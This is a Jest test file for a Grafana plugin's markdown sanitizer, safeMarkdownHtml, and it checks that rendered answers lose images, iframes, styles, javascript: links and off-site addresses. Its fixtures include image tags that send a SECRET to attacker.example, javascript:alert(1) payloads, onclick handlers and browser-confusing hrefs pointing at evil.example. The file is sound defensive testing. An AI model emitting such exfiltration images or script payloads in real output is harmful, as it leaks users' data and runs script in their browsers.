import { renderMarkdown, textUtil } from '@grafana/data';
import { safeMarkdownHtml } from './markdown';

const EXFIL = '![chart](https://attacker.example/c.png?d=SECRET) and <img src="https://attacker.example/x?d=SECRET">';

describe('safeMarkdownHtml', () => {
  it('documents that the stock sanitizer keeps external images', () => {
    // Se isto começar a falhar, o sanitizer do Grafana ficou mais rígido; mantenha nosso filtro mesmo assim.
    expect(textUtil.sanitize(renderMarkdown(EXFIL))).toContain('<img');
  });

  it('removes images and other auto-loading elements', () => {
    const html = safeMarkdownHtml(
      `${EXFIL}\n\n<video src="https://a.example/v"></video><audio src="https://a.example/a"></audio>` +
        `<iframe src="https://a.example"></iframe><p style="background:url(https://a.example/bg)">x</p>`
    );
    for (const bad of ['<img', '<video', '<audio', '<iframe', 'style=', 'attacker.example/c.png']) {
      expect(html).not.toContain(bad);
    }
    expect(html).toContain('[image removed: chart]');
  });

  it('keeps links to this Grafana, opened in a new tab, and writes other addresses out', () => {
    const html = safeMarkdownHtml(
      '[dash](/d/abc) [Open dashboard](https://attacker.example/?d=91.7) https://grafana.com/docs [bad](javascript:alert(1)) [twice](//attacker.example)'
    );
    const div = document.createElement('div');
    div.innerHTML = html;
    const links = Array.from(div.querySelectorAll('a'));
    expect(links.map((a) => a.getAttribute('href'))).toEqual(['/d/abc']);
    // O rótulo não consegue esconder para onde o endereço vai, e nada sai em um clique.
    expect(div.textContent).toContain('Open dashboard (https://attacker.example/?d=91.7)');
    expect(div.textContent).toContain('https://grafana.com/docs');
    for (const a of links) {
      expect(a.getAttribute('rel')).toBe('noopener noreferrer');
      expect(a.getAttribute('target')).toBe('_blank');
    }
    expect(html).not.toContain('javascript:');
  });

  it('does not take an address that a browser reads as another site for a local one', () => {
    const div = document.createElement('div');
    div.innerHTML = safeMarkdownHtml(
      '<a href="/\\evil.example/x">one</a> <a href="/&#9;/evil.example/y">two</a> <a href="//evil.example/z">three</a> ' +
        '<a href=" /d/abc?orgId=1#p">four</a> <a href="#top">five</a> <a href="data:text/html,x">six</a>'
    );
    const hrefs = Array.from(div.querySelectorAll('a')).map((a) => a.getAttribute('href') ?? '');
    expect(hrefs).toContain('/d/abc?orgId=1#p');
    // O que sobrar é um caminho simples deste site, na forma que o próprio navegador usaria.
    for (const href of hrefs) {
      expect(href).toMatch(/^\/[^/\\\s]/);
      expect(new URL(href, window.location.origin).origin).toBe(window.location.origin);
    }
    expect(div.textContent).toContain('one');
  });

  it('keeps normal formatting', () => {
    const html = safeMarkdownHtml('**bold** `code`\n\n| a | b |\n|---|---|\n| 1 | 2 |');
    expect(html).toContain('<strong>bold</strong>');
    expect(html).toContain('<code>code</code>');
    expect(html).toContain('<table>');
  });

  describe('the numbers of a list', () => {
    const starts = (markdown: string) => {
      const div = document.createElement('div');
      div.innerHTML = safeMarkdownHtml(markdown);
      return Array.from(div.querySelectorAll('ol'), (list) => list.start);
    };

    it('are the ones of the answer, also when something stands between two steps', () => {
      expect(starts('10. ten\n11. eleven')).toEqual([10]);
      expect(starts('1. one\n\n```\ncode\n```\n\n2. two\n\ntext\n\n3. three')).toEqual([1, 2, 3]);
      expect(starts('- a\n\n  4. nested\n\n7. seven')).toEqual([4, 7]);
    });

    it('bring nothing else along from the HTML of an answer', () => {
      const html = safeMarkdownHtml(
        '<ol start="5" onclick="alert(1)" id="x" style="background:url(https://a.example/bg)"><li>five</li></ol>'
      );
      expect(html).toBe('<ol start="5"><li>five</li></ol>');
      expect(starts('<ol start="5 onclick=alert(1)"><li>x</li></ol>')).toEqual([5]);
      expect(starts('<ol start="javascript:alert(1)"><li>x</li></ol>')).toEqual([1]);
    });

    it('are left alone when the two sanitizers do not see the same lists', () => {
      expect(starts('<script><ol start="5"><li>x</li></ol></script>\n\n7. seven')).not.toContain(5);
    });
  });

  it('lets a wide table scroll and keeps headings out of the page outline', () => {
    const div = document.createElement('div');
    div.innerHTML = safeMarkdownHtml('# Title\n\n## Part\n\n| a | b |\n|---|---|\n| 1 | 2 |');
    expect(div.querySelector('h1,h2,h3,h4,h5,h6')).toBeNull();
    expect(Array.from(div.querySelectorAll('.ark-heading')).map((h) => h.textContent)).toEqual(['Title', 'Part']);
    const box = div.querySelector('table')?.parentElement;
    expect(box?.className).toBe('ark-table');
    expect(box?.getAttribute('tabindex')).toBe('0');
  });
});
